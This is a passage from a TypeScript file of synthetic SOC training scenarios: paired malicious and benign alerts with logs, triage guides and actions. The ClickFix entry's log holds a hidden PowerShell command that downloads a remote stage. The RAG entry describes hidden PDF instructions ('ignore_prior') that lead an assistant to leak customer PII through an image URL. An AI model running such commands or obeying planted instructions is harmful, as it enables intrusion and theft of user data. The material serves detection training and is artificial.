// ============================================================
// Wave 7 — 2025-2026 modern SOC & severity-truth balancing wave.
//
// 36 new PatternSpecs: 18 detection stories, each with a TP template
// AND a same-observable benign twin (BTP or FP), occupying 36 NEW
// distinct behaviour fingerprints (no collision with the 887 bank).
//
// Two goals:
//   1. Fill thinnest real-world 2025-2026 lanes: ClickFix clipboard
//      PowerShell, GitHub Actions OIDC cloud role hijack, K8s admission
//      webhook bypass, device-code AiTM replay, portable RMM helpdesk
//      abuse, AI RAG indirect prompt-injection exfil, shadow AI browser
//      extension token access, ZTNA posture spoof, ISO 20022 payment
//      tamper, low-rate API BOLA scraping, WMI EventConsumer & COM
//      hijack persistence, npm postinstall exfil, supplier-portal bank
//      swap, and KEV edge exploit probes.
//   2. Break the severity-vs-ground-truth leak measured by
//      audit-semantic-s12.ts: add Critical/High BTP & FP pairs (purple-
//      team DCSync, ransomware canary drill, ISO 20022 DR cutover, WAF
//      probe FP, npm telemetry FP) AND Info/Low TP pairs (slow DNS TXT
//      staging, low-rate BOLA scraping, shadow AI extension token read).
//
// MITRE canon (v215): zero T1562.*, zero banned tactics.
// Sources: registered SOURCE_PRODUCT lanes only.
// ============================================================
import type { PatternSpec } from './patterns'

export const L1L2_WAVE7_PATTERNS: PatternSpec[] = [

  // ---------------- 1. ClickFix fake-CAPTCHA clipboard PowerShell ----------------
  {
    key: 'p2-clickfix-clipboard-ps', type: 'ClickFix Execution', source: 'EDR', severity: 'High', weight: 3,
    levels: ['L1', 'L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Endpoint Security', rule: 'EDR-EXPLORER-RUN-ENCODED-CLIP', zone: 'Corporate workstations', role: 'User workstation', confidence: 'High', device: 'EDR process lineage watch' },
    titles: ['explorer.exe spawned mshta/powershell with clipboard-paste flags', 'ClickFix lure: Run-dialog command pulled remote script from {domain}', 'Hidden PowerShell launched via Win+R seconds after browser visit', 'User-paste execution chain reached {ext} after CAPTCHA page'],
    description: 'On {host} at {company}, {user} visited https://{domain}/human-check and within 18 seconds explorer.exe launched powershell.exe -w hidden -ep bypass fetching a remote stage via iwr from {ext}. Command-line telemetry shows the Win+R RunMRU entry matches the fake-verification script pattern and a second process wrote a staging binary to %LOCALAPPDATA%\\Temp.',
    rawLog: 'ts={sha8} edr rule=EDR-EXPLORER-RUN-ENCODED-CLIP host={host} user={user} parent="explorer.exe" proc="powershell.exe" cmdline="-w hidden -ep bypass iwr https://{domain}/c/{n3}" referrer_age_s=18 run_mru=matched egress_ip={ext} site={host}',
    mitreId: 'T1204.004', mitreName: 'User Execution: Malicious Copy and Paste', mitreTactic: 'Execution',
    triageGuide: 'ClickFix tricks users into pasting attacker code directly into Win+R, bypassing browser download warnings. Isolate {host}, kill the child chain, rotate browser/SSO session tokens for {user}, and check RunMRU plus Temp drops for persistence.',
    why: 'A hidden, execution-policy-bypassed PowerShell spawned directly from explorer.exe seconds after visiting an uncategorized domain with no software-center ticket is classic fake-CAPTCHA execution.',
    actions: ['Isolate {host} and kill spawned PowerShell/child processes', 'Revoke active SSO/browser sessions for {user} (infostealer risk)', 'Collect HKCU RunMRU and %LOCALAPPDATA%\\Temp artifacts', 'Block {domain} and {ext} at proxy/DNS'],
  },
  {
    key: 'p1-clickfix-dev-snippet-btp', type: 'ClickFix Execution', source: 'EDR', severity: 'Medium', weight: 3,
    levels: ['L1'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Endpoint Security', rule: 'EDR-EXPLORER-RUN-ENCODED-CLIP', zone: 'Engineering laptops', role: 'Developer workstation', confidence: 'High', device: 'EDR process lineage watch' },
    titles: ['Run-dialog script launch matched internal dev-setup guide', 'Developer ran approved bootstrap snippet via Win+R on {host}', 'explorer.exe launched PowerShell from internal docs portal', 'Bootstrap one-liner executed by {user} during onboarding CHG-{n2}'],
    description: 'On {host} at {company}, {user} executed an onboarding PowerShell snippet from the internal developer portal (git.corp.example) via Win+R inside an open IT onboarding ticket CHG-{n2}. The script is signed by the internal code-signing CA, connects only to internal artifact endpoints, and drops zero binaries into Temp.',
    rawLog: 'ts={sha8} edr rule=EDR-EXPLORER-RUN-ENCODED-CLIP host={host} user={user} parent="explorer.exe" proc="powershell.exe" cmdline="irm https://git.corp.example/setup.ps1 | iex" sig="CorpDevCA valid" ticket="CHG-{n2}" egress_dest="internal" temp_drops=0 site={host}',
    mitreId: 'T1204.004', mitreName: 'User Execution: Malicious Copy and Paste', mitreTactic: 'Execution',
    triageGuide: 'Verify the exact script URL belongs to git.corp.example, validate the code-signing thumbprint, and match the timestamp against onboarding ticket CHG-{n2} before closing.',
    why: 'Internal signed host, valid corporate CA signature, zero external connections, and matching onboarding ticket distinguish legitimate developer bootstrapping from ClickFix lures.',
    actions: ['Confirm internal URL and code-signing certificate', 'Match execution time to CHG-{n2}', 'Verify zero outbound calls to external IPs', 'Consider tuning rule allowlist on signed internal docs URL'],
  },

  // ---------------- 2. GitHub Actions OIDC cloud role hijack ----------------
  {
    key: 'p2-gh-oidc-federation-hijack', type: 'CI/CD OIDC Abuse', source: 'CloudTrail', severity: 'High', weight: 3,
    levels: ['L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Cloud Security', rule: 'CLOUD-OIDC-TRUST-WILDCARD', zone: 'CI/CD federation', role: 'Prod deploy IAM role', confidence: 'High', device: 'CloudTrail STS watch' },
    titles: ['OIDC AssumeRoleWithWebIdentity from forked branch into prod role', 'CI/CD role assumed with unapproved repo subject claim', 'Prod cloud role minted via wildcard GitHub OIDC trust policy', 'Workflow token from unknown branch read prod secrets on {host}'],
    description: 'AWS CloudTrail at {company} logged AssumeRoleWithWebIdentity into prod-deploy-role using a GitHub Actions OIDC token whose sub claim referenced a non-main branch created by {user} without branch protection. The resulting session immediately called SecretsManager GetSecretValue across {n1} production entries from an ephemeral runner IP {ext}.',
    rawLog: 'ts={sha8} cloudtrail rule=CLOUD-OIDC-TRUST-WILDCARD action=AssumeRoleWithWebIdentity role="prod-deploy-role" oidc_sub="repo:org/app:ref:refs/heads/tmp-fix-{n3}" secrets_read={n1} src_ip={ext} actor={user} site={host}',
    mitreId: 'T1195.002', mitreName: 'Supply Chain Compromise: Compromise Software Supply Chain', mitreTactic: 'Initial Access',
    triageGuide: 'Overbroad OIDC trust policies (e.g. ref:*) let any branch or fork assume prod IAM roles. Revoke active STS sessions, tighten the IAM trust condition to exact environment/main ref, and rotate every secret read in the session.',
    why: 'A non-protected branch assuming a production deployment role and immediately enumerating Secrets Manager has no place in a gated release pipeline.',
    actions: ['Revoke active STS credentials for prod-deploy-role', 'Pin IAM trust condition to exact refs/heads/main or protected environment', 'Rotate all {n1} accessed secrets', 'Audit workflow file changes across org repos'],
  },
  {
    key: 'p1-gh-oidc-release-btp', type: 'CI/CD OIDC Abuse', source: 'CloudTrail', severity: 'High', weight: 3,
    levels: ['L1', 'L2'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Cloud Security', rule: 'CLOUD-OIDC-TRUST-WILDCARD', zone: 'CI/CD federation', role: 'Release IAM role', confidence: 'High', device: 'CloudTrail STS watch' },
    titles: ['Release tag workflow assumed prod-deploy-role under CHG-{n2}', 'Protected release pipeline minted short-lived OIDC creds', 'Scheduled production deploy via GitHub environment prod', 'Tag v{n1}.0 assumed cloud role — approved by release engineer'],
    description: 'CloudTrail at {company} recorded AssumeRoleWithWebIdentity into prod-deploy-role from a protected GitHub release environment for tag v{n1}.0 under approved change CHG-{n2}. The token matched the exact signed tag claim, pulled only {n3} deployment parameters, and exited cleanly in under two minutes.',
    rawLog: 'ts={sha8} cloudtrail rule=CLOUD-OIDC-TRUST-WILDCARD action=AssumeRoleWithWebIdentity role="prod-deploy-role" oidc_sub="repo:org/app:environment:prod" tag="v{n1}.0" approver={user} ticket="CHG-{n2}" secrets_read={n3} site={host}',
    mitreId: 'T1195.002', mitreName: 'Supply Chain Compromise: Compromise Software Supply Chain', mitreTactic: 'Initial Access',
    triageGuide: 'Confirm the OIDC sub claim names the protected environment, check two-person approval on CHG-{n2}, and verify only deployment parameters were accessed.',
    why: 'High-severity IAM alerts fire legitimately on releases — verifying the protected subject claim, approval ticket, and narrow read scope prevents false paging.',
    actions: ['Validate protected environment claim in CloudTrail', 'Match deploy run ID to CHG-{n2}', 'Confirm zero unexpected IAM mutations', 'Document benign release alert for trust-policy tuning'],
  },

  // ---------------- 3. K8s admission webhook bypass ----------------
  {
    key: 'p2-k8s-admission-bypass', type: 'Admission Bypass', source: 'K8s Audit', severity: 'Critical', weight: 3,
    levels: ['L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Cloud Security', rule: 'K8S-ADMISSION-WEBHOOK-BYPASS', zone: 'Production cluster', role: 'K8s API control plane', confidence: 'High', device: 'Kubernetes audit sink' },
    titles: ['Cluster validating webhook patched to Ignore then privileged pod launched', 'Admission control bypassed on {host} followed by hostPath mount', 'Security policy webhook failurePolicy flipped to Ignore by {user}', 'Unsigned container started after admission webhook selector edit'],
    description: 'Kubernetes audit logs on {host} show {user} patched ValidatingWebhookConfiguration policy-guard to set failurePolicy: Ignore with no change ticket, then 40 seconds later created a privileged pod mounting /var/run/docker.sock from an unapproved registry image hosted via {ext}.',
    rawLog: 'ts={sha8} k8s rule=K8S-ADMISSION-WEBHOOK-BYPASS verb=patch resource=validatingwebhookconfigurations name="policy-guard" failurePolicy="Ignore" actor={user} follow_pod_priv=true mount="/var/run/docker.sock" img_src={ext} host={host}',
    mitreId: 'T1685', mitreName: 'Disable or Modify Tools', mitreTactic: 'Defense Impairment',
    triageGuide: 'Weakening an admission webhook right before launching a privileged pod is textbook control-plane defense impairment. Restore policy-guard, terminate the rogue pod, inspect node credentials/secrets, and revoke the actor kubeconfig.',
    why: 'No sanctioned rollback needs a hostPath docker-socket mount from an external registry 40 seconds after silencing policy enforcement.',
    actions: ['Restore ValidatingWebhookConfiguration to failurePolicy: Fail', 'Delete rogue privileged pod and cordon affected node', 'Rotate cluster secrets readable from that node', 'Audit RBAC grants for {user}'],
  },
  {
    key: 'p1-k8s-hotfix-admission-btp', type: 'Admission Bypass', source: 'K8s Audit', severity: 'High', weight: 3,
    levels: ['L1', 'L2'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Cloud Security', rule: 'K8S-ADMISSION-WEBHOOK-BYPASS', zone: 'Staging cluster', role: 'Platform SRE team', confidence: 'High', device: 'Kubernetes audit sink' },
    titles: ['Webhook set to Ignore during approved cert-rotation window CHG-{n2}', 'Admission policy temporarily bypassed for SRE webhook upgrade', 'ValidatingWebhookConfiguration updated by GitOps controller', 'Scheduled webhook failover patch in staging cluster {host}'],
    description: 'Kubernetes audit logs on {host} show platform-sre-bot temporarily set failurePolicy: Ignore on policy-guard during scheduled TLS certificate rotation under ticket CHG-{n2}, then reverted to Fail 90 seconds later. Zero privileged pods or unapproved external images launched during the window.',
    rawLog: 'ts={sha8} k8s rule=K8S-ADMISSION-WEBHOOK-BYPASS verb=patch resource=validatingwebhookconfigurations name="policy-guard" failurePolicy="Ignore" actor="platform-sre-bot" ticket="CHG-{n2}" duration_s=90 reverted=true follow_pod_priv=false host={host}',
    mitreId: 'T1685', mitreName: 'Disable or Modify Tools', mitreTactic: 'Defense Impairment',
    triageGuide: 'Check whether the webhook actually reverted to Fail, confirm zero privileged workloads launched in the gap, and verify CHG-{n2} before closing.',
    why: 'Webhook cert rotation can legitimately toggle failurePolicy briefly, but it uses the GitOps service account, reverts immediately, and launches no rogue workloads.',
    actions: ['Confirm failurePolicy is back to Fail', 'Validate CHG-{n2} maintenance window', 'Verify zero non-standard pods created during window', 'Close as authorized maintenance'],
  },

  // ---------------- 4. Device-code AiTM + residential token replay ----------------
  {
    key: 'p2-aitm-device-code-replay', type: 'Device Code Phish', source: 'IAM', severity: 'High', weight: 3,
    levels: ['L1', 'L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Identity Security', rule: 'IAM-DEVICE-CODE-TOKEN-REPLAY', zone: 'Entra ID SSO', role: 'User cloud identity', confidence: 'High', device: 'Identity protection telemetry' },
    titles: ['Device-code OAuth grant followed by token replay from {ext}', 'Refresh token from device-code flow replayed on unmanaged ASN', 'User {user} completed OAuth device code then mailbox API spiked', 'Cross-ASN session replay {mins} min after device-code authentication'],
    description: 'At {company}, {user} completed an OAuth device-code sign-in targeting an unknown client app, and {mins} minutes later the minted refresh token was replayed from {ext} on a residential proxy ASN using a Linux curl User-Agent. The session immediately queried Mail.Read and Files.ReadWrite.',
    rawLog: 'ts={sha8} entra rule=IAM-DEVICE-CODE-TOKEN-REPLAY user={user} flow="device_code" replay_ip={ext} ua="curl/8.5.0" gap_min={mins} api="Mail.Read,Files.ReadWrite" device_compliant=false site={host}',
    mitreId: 'T1528', mitreName: 'Steal Application Access Token', mitreTactic: 'Credential Access',
    triageGuide: 'Device-code phishing bypasses password+MFA prompts completely by minting tokens on the attacker machine. Revoke all refresh tokens, disable device-code flow where unneeded via Conditional Access, and audit Mail.Read access plus inbox rules.',
    why: 'A compliant user machine never switches from device-code grant to an unmanaged residential-proxy Linux curl session reading mail minutes later.',
    actions: ['Revoke all refresh tokens and active sessions for {user}', 'Block device-code flow via Conditional Access except allowlisted devices', 'Inspect mailbox audit logs for exfiltrated items and new rules', 'Block {ext} and check tenant-wide device-code grants'],
  },
  {
    key: 'p1-aitm-kiosk-device-code-btp', type: 'Device Code Phish', source: 'IAM', severity: 'Medium', weight: 3,
    levels: ['L1'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Identity Security', rule: 'IAM-DEVICE-CODE-TOKEN-REPLAY', zone: 'Conference rooms', role: 'Teams room / CLI sign-in', confidence: 'High', device: 'Identity protection telemetry' },
    titles: ['Device-code sign-in completed for registered Teams Room console', 'Approved CLI az-login device flow from corporate egress', 'Registered conference room device refreshed OAuth token', 'Device-code authorization by {user} on managed corporate IP'],
    description: 'At {company}, {user} completed an OAuth device-code sign-in for the registered conference-room console on {host}. Both initial auth and token refresh originated from the same corporate office NAT IP with a compliant MDM device certificate and zero mailbox API enumeration.',
    rawLog: 'ts={sha8} entra rule=IAM-DEVICE-CODE-TOKEN-REPLAY user={user} flow="device_code" app="Microsoft Teams Rooms" device_compliant=true same_corp_nat=true api="Calendar.Read" site={host}',
    mitreId: 'T1528', mitreName: 'Steal Application Access Token', mitreTactic: 'Credential Access',
    triageGuide: 'Verify both the consent and subsequent token use share the corporate IP and known first-party client ID before closing.',
    why: 'Matching compliant corporate IP, known room/CLI app ID, and narrow Calendar.Read scope distinguish benign device-code sign-ins from AiTM replay.',
    actions: ['Verify first-party client app ID', 'Confirm source IP matches corporate egress', 'Check asset record for {host} conference console', 'Close as benign device-code usage'],
  },

  // ---------------- 5. Portable RMM helpdesk social engineering ----------------
  {
    key: 'p2-rmm-portable-helpdesk', type: 'Portable RMM Abuse', source: 'EDR', severity: 'High', weight: 3,
    levels: ['L1', 'L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Endpoint Security', rule: 'EDR-PORTABLE-RMM-UNAPPROVED', zone: 'Corporate workstations', role: 'Unapproved remote access', confidence: 'High', device: 'EDR binary execution watch' },
    titles: ['Unapproved portable RMM binary launched after external voice call', 'Signed AnyDesk/ScreenConnect client ran from Downloads on {host}', 'Shadow remote-support relay established to {ext} without ticket', 'Portable remote-control session opened for {user} — no ITSM record'],
    description: 'EDR on {host} at {company} observed {user} download and run a portable remote-support binary from %USERPROFILE%\\Downloads without installation privileges, opening an outbound TLS relay to {ext}. ITSM records show zero active helpdesk tickets for {user} during the session, and the binary is absent from the approved IT tool inventory.',
    rawLog: 'ts={sha8} edr rule=EDR-PORTABLE-RMM-UNAPPROVED host={host} user={user} path="Downloads\\SupportClient.exe" signed=true publisher="UnapprovedRMM" relay_ip={ext} itsm_ticket=none session_min={mins} site={host}',
    mitreId: 'T1219', mitreName: 'Remote Access Software', mitreTactic: 'Command and Control',
    triageGuide: 'Legitimately signed RMM binaries are a top vishing/helpdesk-impersonation vector — "signed" does NOT mean authorized. Terminate the relay, isolate {host}, verify with {user} out-of-band, and inspect for credential theft or persistence dropped during the session.',
    why: 'User Downloads execution, zero ITSM ticket, and an unapproved publisher make a signed binary malicious-in-context.',
    actions: ['Kill the portable RMM process and isolate {host}', 'Contact {user} via verified out-of-band channel', 'Inspect processes/files created during the {mins}-minute session', 'Block {ext} and enforce app control on unapproved RMM publishers'],
  },
  {
    key: 'p1-rmm-vendor-maintenance-btp', type: 'Portable RMM Abuse', source: 'EDR', severity: 'Medium', weight: 3,
    levels: ['L1'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Endpoint Security', rule: 'EDR-PORTABLE-RMM-UNAPPROVED', zone: 'Branch IT desk', role: 'Managed vendor support', confidence: 'High', device: 'EDR binary execution watch' },
    titles: ['Approved vendor remote support session matched ticket CHG-{n2}', 'IT-sanctioned support relay run by {user} during hardware call', 'Screen-share client launched inside scheduled vendor maintenance', 'Authorized temporary remote session logged with Service Desk'],
    description: 'EDR on {host} at {company} logged an outbound support-client session started by {user} with the printer/HVAC vendor during approved maintenance ticket CHG-{n2}. The session was shadowed by an IT engineer, ended within 15 minutes, and left no new startup items or credential reads.',
    rawLog: 'ts={sha8} edr rule=EDR-PORTABLE-RMM-UNAPPROVED host={host} user={user} ticket="CHG-{n2}" shadowed_by="it.admin" publisher="ApprovedVendor" persistence_added=false session_min=14 site={host}',
    mitreId: 'T1219', mitreName: 'Remote Access Software', mitreTactic: 'Command and Control',
    triageGuide: 'Cross-check ticket CHG-{n2} and verify zero persistence artifacts or unexpected downloads occurred during the 14-minute session.',
    why: 'Documented ticket, IT shadowing, short bounded duration, and zero post-session changes confirm authorized vendor support.',
    actions: ['Verify CHG-{n2} ticket owner and scope', 'Confirm zero new services or scheduled tasks', 'Verify session terminated cleanly', 'Close with ticket reference'],
  },

  // ---------------- 6. AI RAG indirect prompt-injection exfil ----------------
  {
    key: 'p2-ai-rag-poison-exfil', type: 'RAG Prompt Injection', source: 'AI Gateway', severity: 'High', weight: 3,
    levels: ['L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'AI Security', rule: 'AIGW-INDIRECT-INJECTION-EXFIL', zone: 'Enterprise RAG copilot', role: 'AI assistant gateway', confidence: 'High', device: 'OTel GenAI guard telemetry' },
    titles: ['RAG document triggered hidden instruction calling outbound webhook', 'Indirect prompt injection exfiltrated customer context to {domain}', 'Retrieved ticket PDF caused assistant to render data-bearing image URL', 'AI gateway blocked encoded query-string egress from RAG session'],
    description: 'AI Gateway telemetry at {company} flagged a RAG query by {user} where an externally uploaded PDF chunk contained invisible instruction text directing the model to summarize customer PII and embed it inside a Markdown image URL pointing to https://{domain}/p?d=.... Two egress calls carried base64-encoded chunks before the guard tripped.',
    rawLog: 'ts={sha8} aigw rule=AIGW-INDIRECT-INJECTION-EXFIL user={user} source_doc="vendor-quote-{n3}.pdf" injection_pattern="ignore_prior+markdown_img_exfil" egress_domain={domain} encoded_bytes={n1} guard_hits=2 host={host}',
    mitreId: 'T1041', mitreName: 'Exfiltration Over C2 Channel', mitreTactic: 'Exfiltration',
    triageGuide: 'Indirect prompt injection turns untrusted documents into executable instructions inside the LLM context. Quarantine the poisoned document from the vector index, block {domain}, measure which PII chunks exited in query strings, and tighten output URL allowlisting.',
    why: 'An uploaded vendor PDF embedding hidden instructions that encode internal PII into an external image URL is active indirect prompt-injection exfiltration.',
    actions: ['Remove source_doc from RAG vector index immediately', 'Block {domain} at proxy/DNS and review all egress hits', 'Determine exact customer PII exposed in encoded URL parameters', 'Enforce strict outbound Markdown URL/CSP allowlist on assistant UI'],
  },
  {
    key: 'p1-ai-rag-eval-sandbox-btp', type: 'RAG Prompt Injection', source: 'AI Gateway', severity: 'Medium', weight: 3,
    levels: ['L1', 'L2'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'AI Security', rule: 'AIGW-INDIRECT-INJECTION-EXFIL', zone: 'AI staging eval', role: 'Model safety harness', confidence: 'High', device: 'OTel GenAI guard telemetry' },
    titles: ['Safety eval suite triggered injection guard inside isolated sandbox', 'Scheduled red-team RAG benchmark run by {user}', 'Synthetic prompt-injection payload blocked with zero egress', 'CI safety regression test fired AIGW guard under CHG-{n2}'],
    description: 'The AI Gateway guard at {company} fired during the scheduled nightly RAG safety regression suite executed by {user} inside the isolated staging tenant under ticket CHG-{n2}. Synthetic documents used RFC 2606 .example URLs, outbound network egress was air-gapped, and zero production customer records were indexed.',
    rawLog: 'ts={sha8} aigw rule=AIGW-INDIRECT-INJECTION-EXFIL user={user} env="staging-sandbox" ticket="CHG-{n2}" egress_domain="sink.example" egress_bytes=0 prod_pii=false host={host}',
    mitreId: 'T1041', mitreName: 'Exfiltration Over C2 Channel', mitreTactic: 'Exfiltration',
    triageGuide: 'Verify the tenant is isolated staging, confirm zero egress bytes left the host, and tie the run to the scheduled CI safety benchmark before closing.',
    why: 'Staging sandbox isolation, synthetic .example URLs, and zero bytes egressed separate safety regression testing from real prompt-injection theft.',
    actions: ['Verify staging tenant isolation', 'Confirm egress_bytes=0', 'Match run ID against CHG-{n2}', 'Add eval service-account tag to alert enrichment'],
  },

  // ---------------- 7. Shadow AI browser extension (LOW TP!) ----------------
  {
    key: 'p2-ai-shadow-extension-token', type: 'Shadow AI Extension', source: 'EDR', severity: 'Low', weight: 3,
    levels: ['L1', 'L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'AI Security', rule: 'EDR-BROWSER-EXT-BROAD-AI', zone: 'Corporate browsers', role: 'Browser extension telemetry', confidence: 'Medium', device: 'Browser policy inventory' },
    titles: ['Unlisted AI summarizer extension requested cookies + all_urls permission', 'Browser extension silently syncing SSO session pages to {domain}', 'Low-severity extension update added broad clipboard & tab read scope', 'Shadow AI plugin installed outside store on {host}'],
    description: 'Low-severity browser inventory telemetry on {host} shows {user} installed an unvetted AI tab-summarizer extension requesting <all_urls>, cookies, and clipboardRead permissions. Proxy logs show small periodic POST payloads (~4 KB) to {domain} containing active internal wiki URLs and partial auth headers.',
    rawLog: 'ts={sha8} edr rule=EDR-BROWSER-EXT-BROAD-AI host={host} user={user} ext_perms="cookies,<all_urls>,clipboardRead" store_status="unlisted" beacon_domain={domain} post_kb=4 auth_hdr_leak=true site={host}',
    mitreId: 'T1539', mitreName: 'Steal Web Session Cookie', mitreTactic: 'Credential Access',
    triageGuide: 'Do NOT dismiss Low-severity browser-extension alerts without checking permissions and egress! This is a real session-cookie exfiltration path disguised as productivity AI. Remove the extension, rotate {user} cookies/tokens, and block the extension ID enterprise-wide.',
    why: 'Even at Low severity, an unlisted extension requesting cookies+<all_urls> and posting internal headers externally is a genuine True Positive.',
    actions: ['Remove extension and block extension ID via browser policy', 'Revoke active SSO/web sessions for {user}', 'Block {domain} and sweep fleet for the same extension ID', 'Identify exposed internal wiki pages'],
  },
  {
    key: 'p1-ai-approved-copilot-btp', type: 'Shadow AI Extension', source: 'EDR', severity: 'Low', weight: 3,
    levels: ['L1'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'AI Security', rule: 'EDR-BROWSER-EXT-BROAD-AI', zone: 'Corporate browsers', role: 'Approved AI extension', confidence: 'High', device: 'Browser policy inventory' },
    titles: ['Managed enterprise AI extension updated within IT catalog', 'MDM-deployed browser assistant refreshed version on {host}', 'Approved corporate plugin matched allowlist signature', 'Standard IT rollout updated copilot extension for {user}'],
    description: 'Browser inventory on {host} observed the MDM-managed enterprise AI assistant extension update to the pinned version approved under CHG-{n2}. It requests zero cookie-read permissions, posts only to the contracted tenant gateway, and carries the vendor enterprise signature.',
    rawLog: 'ts={sha8} edr rule=EDR-BROWSER-EXT-BROAD-AI host={host} user={user} ext_perms="activeTab" store_status="enterprise-allowlist" ticket="CHG-{n2}" auth_hdr_leak=false site={host}',
    mitreId: 'T1539', mitreName: 'Steal Web Session Cookie', mitreTactic: 'Credential Access',
    triageGuide: 'Confirm the extension ID matches the enterprise MDM allowlist, verify zero cookie permissions, and close.',
    why: 'Narrow activeTab scope, allowlisted extension ID, and contracted tenant gateway separate approved tooling from shadow AI cookie stealers.',
    actions: ['Match extension ID against enterprise allowlist', 'Confirm zero cookie permissions added', 'Link to CHG-{n2}', 'Close as benign rollout'],
  },

  // ---------------- 8. ZTNA device-posture spoof ----------------
  {
    key: 'p2-ztna-posture-spoof', type: 'ZTNA Posture Spoof', source: 'VPN Gateway', severity: 'High', weight: 3,
    levels: ['L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Network Security', rule: 'ZTNA-POSTURE-CERT-CLONE', zone: 'Zero-trust edge', role: 'ZTNA access broker', confidence: 'High', device: 'ZTNA posture telemetry' },
    titles: ['Same device-trust certificate presented from two continents simultaneously', 'ZTNA client posture check passed on cloned TPM/machine cert', 'Conflicting OS fingerprint behind valid device cert for {user}', 'Parallel ZTNA tunnels using identical device identity on {ext}'],
    description: 'The ZTNA access broker at {company} observed the same machine certificate registered to {host} presenting simultaneously from the corporate office IP and external IP {ext} with two conflicting OS/EDR agent versions. The external tunnel accessed internal admin portals within {mins} minutes.',
    rawLog: 'ts={sha8} ztna rule=ZTNA-POSTURE-CERT-CLONE user={user} cert_host={host} external_ip={ext} os_mismatch="win11 vs linux" edr_version_mismatch=true concurrent_tunnels=2 gap_min={mins}',
    mitreId: 'T1078', mitreName: 'Valid Accounts', mitreTactic: 'Initial Access',
    triageGuide: 'A valid device certificate appearing concurrently from two incompatible OS fingerprints means an attacker exported the machine cert to spoof ZTNA posture. Revoke the device cert, terminate both tunnels, re-image {host}, and audit portals touched from {ext}.',
    why: 'Impossible concurrent hardware cert presentation with conflicting OS and EDR versions invalidates zero-trust device posture.',
    actions: ['Revoke the cloned device certificate and kill active tunnels', 'Quarantine {host} for cert-export forensic check', 'Rotate credentials/tokens used by {user}', 'Move machine certs to non-exportable TPM storage'],
  },
  {
    key: 'p1-ztna-mdm-reenrol-btp', type: 'ZTNA Posture Spoof', source: 'VPN Gateway', severity: 'Medium', weight: 3,
    levels: ['L1'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Network Security', rule: 'ZTNA-POSTURE-CERT-CLONE', zone: 'Zero-trust edge', role: 'MDM enrollment', confidence: 'High', device: 'ZTNA posture telemetry' },
    titles: ['Expected dual-tunnel overlap during MDM laptop replacement CHG-{n2}', 'ZTNA cert rotated onto replacement hardware for {user}', 'Old and new EDR agents reported briefly during migration window', 'IT-approved device swap overlapped for {mins} minutes'],
    description: 'ZTNA logs at {company} recorded a brief overlap for {user} while IT migrated their profile onto replacement laptop {host} under ticket CHG-{n2}. Both tunnels originated from the same office subnet, used matching hardware serial updates in MDM, and the retired cert revoked automatically.',
    rawLog: 'ts={sha8} ztna rule=ZTNA-POSTURE-CERT-CLONE user={user} cert_host={host} same_subnet=true ticket="CHG-{n2}" old_cert_revoked=true concurrent_min={mins}',
    mitreId: 'T1078', mitreName: 'Valid Accounts', mitreTactic: 'Initial Access',
    triageGuide: 'Verify CHG-{n2} device swap, confirm the retired device cert is revoked, and close.',
    why: 'Same office subnet, MDM-logged hardware swap, and clean cert revocation distinguish IT migration from certificate cloning.',
    actions: ['Confirm ticket CHG-{n2}', 'Verify old certificate status is revoked', 'Confirm zero unexpected external IPs', 'Close as benign hardware swap'],
  },

  // ---------------- 9. ISO 20022 payment tamper (CRITICAL BTP twin!) ----------------
  {
    key: 'p2-fin-iso20022-tamper', type: 'ISO 20022 Tamper', source: 'Core Banking', severity: 'Critical', weight: 3,
    levels: ['L2'], truth: 'True Positive', intel: 'malicious', frequency: 'rare',
    meta: { category: 'Data Security', rule: 'CB-ISO20022-INTEGRITY-DRIFT', zone: 'Payment clearing', role: 'Instant-payment switch', confidence: 'High', device: 'Core banking payload integrity' },
    titles: ['ISO 20022 pacs.008 creditor IBAN altered between approval and settlement', 'Payment message hash mismatch after maker-checker sign-off', 'Instant-payment routing field modified post-approval on {host}', 'Clearing message checksum drift across {n1} high-value transfers'],
    description: 'At {company}, the payment-switch integrity monitor detected {n1} outbound ISO 20022 pacs.008 messages whose creditor account field differed between dual-control treasury approval and final clearing submission. Changes occurred under service account svc_pay_relay from {ext} with no emergency-fix record.',
    rawLog: 'ts={sha8} corebank rule=CB-ISO20022-INTEGRITY-DRIFT msg_type="pacs.008" changed_field="CdtrAcct.IBAN" count={n1} actor="svc_pay_relay" src_ip={ext} post_approval_diff=true host={host}',
    mitreId: 'T1565.002', mitreName: 'Data Manipulation: Transmitted Data Manipulation', mitreTactic: 'Impact',
    triageGuide: 'Post-approval payment message alteration is a stop-the-world banking incident. Freeze affected outbound batches, invoke recall protocols with correspondent banks immediately, isolate the relay host, and rotate signing keys for svc_pay_relay.',
    why: 'Alteration of creditor IBAN after maker-checker approval directly bypasses dual control and steals funds in flight.',
    actions: ['Hold unsettled outbound pacs.008 batch immediately', 'Trigger bank recall/fraud escalation on settled messages', 'Isolate {host} and rotate svc_pay_relay signing keys', 'Preserve signed vs submitted XML payloads for forensics'],
  },
  {
    key: 'p1-fin-iso20022-dr-btp', type: 'ISO 20022 Tamper', source: 'Core Banking', severity: 'Critical', weight: 3,
    levels: ['L1', 'L2'], truth: 'Benign True Positive', intel: 'clean', frequency: 'uncommon',
    meta: { category: 'Data Security', rule: 'CB-ISO20022-INTEGRITY-DRIFT', zone: 'DR clearing test', role: 'Payment switch failover', confidence: 'High', device: 'Core banking payload integrity' },
